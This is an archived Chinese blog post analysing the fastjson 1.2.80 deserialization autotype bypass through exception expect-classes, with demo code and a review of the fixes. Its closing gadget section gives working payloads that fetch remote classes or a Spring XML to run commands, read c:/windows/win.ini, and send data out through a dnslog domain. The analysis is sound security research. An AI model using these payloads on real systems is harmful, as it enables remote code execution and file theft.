---
title: fastjson 1.2.80 漏洞分析 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/fastjson-1280
published_at: '2022-09-20'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Java
- 反序列化
summary: 回顾fastjson历史漏洞 fastjson1.2.47是通过MiscCodec向白名单缓存中put任意类。
license: 版权归原作者所有
content_hash: sha256:2a24ad36ec6f622ed9d3e35be8e23943fed9fba73071d796e2e5883183e45422
---

> **原文标题**：fastjson 1.2.80 漏洞分析 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/fastjson-1280>
> **发布日期**：2022-09-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# fastjson 1.2.80 漏洞分析

回顾fastjson历史漏洞 fastjson1.2.47是通过MiscCodec向白名单缓存中put任意类。

Y4er2022年9月20日5 分钟阅读

[#Java](/tags/Java/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

文章目录

[回顾fastjson历史漏洞](#回顾fastjson历史漏洞)[详细分析](#详细分析)[修复](#修复)[gadget](#gadget)[groovy](#groovy)[jdbc](#jdbc)[aspectj](#aspectj)[参考](#参考)

学习一下浅蓝的《Hacking JSON》议题。

## 回顾fastjson历史漏洞

fastjson1.2.47是通过MiscCodec向白名单缓存中put任意类。

![image.png](./images/01.webp)

fastjson1.2.68是用的期望类，

找实现了AutoCloseable接口的子类中的危险操作。

![image.png](./images/02.webp)

1.2.68的修复方式简单粗暴，将`java.lang.Runnable`、`java.lang.Readable`和`java.lang.AutoCloseable`加入了黑名单，那么1.2.80用的就是另一个期望类：异常类Throwable。

![image.png](./images/03.webp)

## 详细分析

![image.png](./images/04.webp)

浅蓝给了两张图说明他的挖掘思路。

关键点就在于**反序列化setter method parameter OR public field（无视autotype）时添加类到白名单**

![image.png](./images/05.webp)

给了上图的挖掘思路，那么我们就要弄明白为什么setter参数、公有字段、构造函数参数这三个点的类型会被加到白名单缓存mapping中。

先写几个demo来看

```java
import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.util.TypeUtils;

import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.concurrent.ConcurrentMap;

public class Main {
    public static void main(String[] args) throws Exception {
        String json2 = new String(Files.readAllBytes(Paths.get("1.txt")));
        try {
            Object parse = JSON.parse(json2);
            System.out.println(parse);
        } catch (Exception e) {
            e.printStackTrace();
        }
        Field mappings = TypeUtils.class.getDeclaredField("mappings");
        mappings.setAccessible(true);
        ConcurrentMap<String, Class<?>> o = (ConcurrentMap<String, Class<?>>) mappings.get(TypeUtils.class);
        System.out.println("----------------");
        o.forEach((k, v) -> {
            if (k.contains("My")) {
                System.out.println(k);
            }
        });

    }
}
```

```java
public class MyClass {
    public String name;
}
```

```java
public class MyException extends Throwable {
    private MyClass clazz;

    public void setClazz(MyClass clazz) {
        this.clazz = clazz;
    }
}
```

我们构造一个json来讲解漏洞原理

```json
{
    "a":{
        "@type":"java.lang.Exception",
        "@type":"MyException",
        "clazz":{},
        "stackTrace":[]
    },
    "b":{
        "@type":"MyClass","name":"asd"
    }
}
```

a部分就是众所周知的期望类，用继承了Exception的MyException类作为type。

在`com.alibaba.fastjson.parser.ParserConfig#checkAutoType(java.lang.String, java.lang.Class<?>, int)`中

![image.png](./images/06.webp)

expectClassFlag为true，所以会从classloader中加载MyException拿到class

并且期望类不为空时会把目标类加入到类缓存中`TypeUtils.addMapping(typeName, clazz)`

![image.png](./images/07.webp)

解决完两个type标签之后，现在来看clazz标签的解析过程

因为是异常类，所以在`com.alibaba.fastjson.parser.DefaultJSONParser#parseObject(java.util.Map, java.lang.Object)`拿到的是ThrowableDeserializer反序列化器

![image.png](./images/08.webp)

深究getDeserializer函数

![image.png](./images/09.webp)

如果是type传入的是Class则进入`com.alibaba.fastjson.parser.ParserConfig#getDeserializer(java.lang.Class<?>, java.lang.reflect.Type)`

这个函数中会针对不同类的class类型分配相应的反序列化器

![image.png](./images/10.webp)

并且最终都会将type和deserializer的对应关系put到自身的deserializers map中`com.alibaba.fastjson.parser.ParserConfig#putDeserializer`

![image.png](./images/11.webp)

拿到对应的反序列化器之后进入`com.alibaba.fastjson.parser.deserializer.ThrowableDeserializer#deserialze`

![image.png](./images/12.webp)

先createException通过构造函数创建异常实例，然后通过getDeserializer拿到对应的反序列化器，然后用反序列化器拿到对应字段的字段反序列化实例FieldDeserializer

![image.png](./images/13.webp)

如果value不是fieldClass类型的会进入`com.alibaba.fastjson.util.TypeUtils#cast(java.lang.Object, java.lang.reflect.Type, com.alibaba.fastjson.parser.ParserConfig)`进行类型转换

多次判断之后会进入`com.alibaba.fastjson.util.TypeUtils#cast(java.lang.Object, java.lang.Class<T>, com.alibaba.fastjson.parser.ParserConfig)`

![image.png](./images/14.webp)

在这个函数中会根据传入对象的具体类型来进行对应的类型转换操作，因为我们传入的是`"clazz":{}`也就是一个JSONObject，所以走到Map的类型转换，进入

`com.alibaba.fastjson.util.TypeUtils#castToJavaBean(java.util.Map<java.lang.String,java.lang.Object>, java.lang.Class<T>, com.alibaba.fastjson.parser.ParserConfig)`

![image.png](./images/15.webp)

在这里又一次进入getDeserializer，而此时参数是MyException类clazz字段的类型，即MyClass。

那么重点来了，此时在`com.alibaba.fastjson.parser.ParserConfig#getDeserializer(java.lang.Class<?>, java.lang.reflect.Type)`函数中

![image.png](./images/16.webp)

调用自身putDeserializer函数，填充ParserConfig自身的`this.deserializers.put(type, deserializer)`

而在`com.alibaba.fastjson.parser.ParserConfig#checkAutoType(java.lang.String, java.lang.Class<?>, int)`中

![image.png](./images/17.webp)

在反序列化json中的b标签时，对`"@type":"MyClass"`进行checkAutoType时就能拿到MyClass类而不会抛出异常了。

到此分析结束。捋一下思路，根据异常类作为期望类时，会先用构造函数创建出MyException实例，然后绑定对应字段，调用setter。而字段类型MyClass在进入getDeserializer函数时会被put到ParserConfig的deserializers列表中，这样造成在checkautotype时可以通过deserializers拿到对应的MyClass类而不会为null。

类字段如此，构造函数的参数和setter的参数应该也是大差不差。

## 修复

1. <https://github.com/alibaba/fastjson/commit/35db4adad70c32089542f23c272def1ad920a60d>
2. <https://github.com/alibaba/fastjson/commit/8f3410f81cbd437f7c459f8868445d50ad301f15>

除了黑白名单的变化以外就是直接端掉异常类这条路。

![image.png](./images/18.webp)

并且在加类缓存时多了一次autotype判断

![image.png](./images/19.webp)

## gadget

整理一下poc，一些探测版本、探测依赖什么的懒得弄了。

### groovy

依赖groovy

```json
{
    "@type":"java.lang.Exception",
    "@type":"org.codehaus.groovy.control.CompilationFailedException",
    "unit":{}
}

{
    "@type":"org.codehaus.groovy.control.ProcessingUnit",
    "@type":"org.codehaus.groovy.tools.javac.JavaStubCompilationUnit",
    "config":{
     "@type":"org.codehaus.groovy.control.CompilerConfiguration",
     "classpathList":"http://127.0.0.1:8090/"
    }
}
```

`META-INF/services/org.codehaus.groovy.transform.ASTTransformation` 文件中写Evil，然后创建一个Evil类写自己的命令执行代码。

![image.png](./images/20.webp)

### jdbc

依赖jython+postgresql+spring-context

```json
{
    "a":{
    "@type":"java.lang.Exception",
    "@type":"org.python.antlr.ParseException",
    "type":{}
    },
    "b":{
        "@type":"org.python.core.PyObject",
        "@type":"com.ziclix.python.sql.PyConnection",
        "connection":{
            "@type":"org.postgresql.jdbc.PgConnection",
            "hostSpecs":[
                {
                    "host":"127.0.0.1",
                    "port":2333
                }
            ],
            "user":"user",
            "database":"test",
            "info":{
                "socketFactory":"org.springframework.context.support.ClassPathXmlApplicationContext",
                "socketFactoryArg":"http://127.0.0.1:8090/exp.xml"
            },
            "url":""
        }
    }
}
```

```xml
<beans xmlns="http://www.springframework.org/schema/beans"
xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
xsi:schemaLocation="http://www.springframework.org/schema/beans
http://www.springframework.org/schema/beans/spring-beans.xsd">
<bean id="pb" class="java.lang.ProcessBuilder">
  <constructor-arg>
    <list value-type="java.lang.String" >
       <value>cmd</value>
       <value>/c</value>
       <value>calc</value>
    </list>
  </constructor-arg>
  <property name="whatever" value="#{pb.start()}"/>
</bean>
</beans>
```

![image.png](./images/21.webp)

### aspectj

分三次打

```json
{
    "@type":"java.lang.Exception",
    "@type":"org.aspectj.org.eclipse.jdt.internal.compiler.lookup.SourceTypeCollisionException"
}
```

```json
{
    "@type":"java.lang.Class",
    "val":{
        "@type":"java.lang.String"{
        "@type":"java.util.Locale",
        "val":{
            "@type":"com.alibaba.fastjson.JSONObject",
             {
                "@type":"java.lang.String"
                "@type":"org.aspectj.org.eclipse.jdt.internal.compiler.lookup.SourceTypeCollisionException",
                "newAnnotationProcessorUnits":[{}]
            }
        }
    }
```

```json
{
    "x":{
        "@type":"org.aspectj.org.eclipse.jdt.internal.compiler.env.ICompilationUnit",
        "@type":"org.aspectj.org.eclipse.jdt.internal.core.BasicCompilationUnit",
        "fileName":"c:/windows/win.ini"
    }
}
```

![image.png](./images/22.webp)

回显可以用报错或者dnslog，只改第三部分的payload为

```json
{
    "@type":"java.lang.Character"
    {
        "c":{
            "@type":"org.aspectj.org.eclipse.jdt.internal.compiler.env.ICompilationUnit",
            "@type":"org.aspectj.org.eclipse.jdt.internal.core.BasicCompilationUnit",
            "fileName":"c:/windows/win.ini"
    }
}
```

![image.png](./images/23.webp)

dnslog win平台下我没成功

```json
{ "a":{"@type":"org.aspectj.org.eclipse.jdt.internal.compiler.env.ICompilationUnit","@type":"org.aspectj.org.eclipse.jdt.internal.core.BasicCompilationUnit","fileName":"1.txt"},
"b":{"@type":"java.net.Inet4Address","val":{"@type":"java.lang.String"{"@type":"java.util.Locale","val":{"@type":"com.alibaba.fastjson.JSONObject",{
"@type": "java.lang.String""@type":"java.util.Locale","language":{"@type":"java.lang.String"{"$ref":"$"},"country":"x.xnfhnufo.dnslog.pw"}}
}}
```

su18整理了很多payload在他的GitHub上，[放个链接在这](https://github.com/su18/hack-fastjson-1.2.80)

## 参考

1. [《Hacking JSON》](https://github.com/knownsec/KCon/blob/master/2022/Hacking%20JSON%E3%80%90KCon2022%E3%80%91.pdf)
2. <https://hosch3n.github.io/2022/09/01/Fastjson1-2-80%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/>
3. <https://moonsec.top/articles/112>
4. <https://github.com/su18/hack-fastjson-1.2.80>

文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。

[← 上一篇**Cloudflare Tunnel 内网穿透**](/posts/cloudflare-tunnel/)

[下一篇 →**Doop学习 part 1**](/posts/doop-1/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年4月12日4 分钟阅读

## [VMware vROPS 文件读取到反序列化RCE](/posts/vmware-vrops-fileread-to-rce/)

配置调试 修改/opt/vmware/etc/vmware-vcops-firewall.conf配置文件，修改加上自己的端口然后vmware-vcops-firewall restart开防火墙。

[#vROPS](/tags/vROPS/)[#RCE](/tags/RCE/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#Java](/tags/Java/)

[→](/posts/vmware-vrops-fileread-to-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2020年9月30日14 分钟阅读

## [Java Agent实现反序列化注入内存shell](/posts/javaagent-tomcat-memshell/)

本文将要讲解的是通过Java agent拦截修改关键类的字节码，最大程度实现一套代码通用注入内存shell。

[#shell](/tags/shell/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#Java](/tags/Java/)[#Agent](/tags/Agent/)[#内存马](/tags/%E5%86%85%E5%AD%98%E9%A9%AC/)

[→](/posts/javaagent-tomcat-memshell/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2020年6月16日9 分钟阅读

## [fastjson 1.2.68 bypass autotype](/posts/fastjson-bypass-autotype-1268/)

首先判断非空和安全模式以及typename长度来决定是否进行autotype。

[#Java](/tags/Java/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

[→](/posts/fastjson-bypass-autotype-1268/)
